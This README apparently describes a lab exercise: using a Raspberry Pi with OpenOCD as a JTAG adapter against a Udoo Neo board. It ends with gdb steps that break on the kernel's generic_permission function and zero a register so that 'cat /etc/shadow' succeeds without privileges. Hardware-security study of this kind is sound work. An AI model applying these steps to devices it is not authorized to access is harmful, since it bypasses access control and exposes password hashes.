# Raspberry pi as Jtag adapter

### Installing Openocd on raspberry pi (raspbian os):

```
sudo apt-get install git autoconf libtool make pkg-config libusb-1.0-0 libusb-1.0-0-dev telnet
git clone git://git.code.sf.net/p/openocd/code openocd
cd openocd/
./bootstrap
./configure --enable-maintainer-mode --enable-bcm2835gpio --enable-sysfsgpio
make -j4
sudo make install
```
### Jtag Pin Out

| Func  | GPIO | PIN# |
| ------------- | ------------- | ------------- |
| TCK  | GPIO11  | 23 |
| TMS  | GPIO25  | 22 |
| TDI  | GPIO10  | 19 |
| TD0  | GPIO9   | 21 |
| SRST  | GPIO18  | 12 |
| TRST  | GPIO7 | 26 |
| GND  | GND  | 20 |

# Udoo neo as target
### Jtag Pin In
| Func  | PIN# |
| ------------- | ------------- |
| GND  | 2 |
| NRST  | 3 |
| TCK  | 4 |
| TDI  | 5 |
| TMS  | 6 |
| TD0  | 8 |

![alt text](https://github.com/rohiniNarasipur/Jtag/blob/master/IMAG2821.jpg "Jtag")

### Commands to be run on raspberry pi
Open an openocd session in one terminal
```
openocd -f rapsberry.txt -f imx6cortexa9.cfg
```
Open gdb session in another terminal
```
gdb-multiarch
set arch arm
target remote :3333
Ctrl+c
c 
Ctrl+c
```
### Opening an Udoo Neo terminal
```
minicom -w
```
#### Find the address of the generic_permission function
```
cat /proc/kallsyms | grep -i generic_permission
```

#### See the function implementation starting from the address up to 70 lines
```
x/70i 0x800e2a90
```
## Gdb commands to execute escalation of privilege: 
1. Put a hardware breakpoint at the starting address of the function (raspberry pi terminal)
```
b *0x800e2a90
c
```
2. In udoo neo terminal
```
cat /etc/shadow
```
3. If the above breakpoint keeps stopping even before giving the cat /etc/shadow command then use the following brekapoint:
```
d 1
b *0x800e2adc
c
```
4. Give cat /etc/shadow (If not already done) on udoo neo terminal
5. Once the above breakpoint is hit (raspberry pi terminal):
```
b *0x800e2b34
c
step i
i r
set $r0=0
c
```
6. You should be able to see the contents of the file on the udoo neo terminal.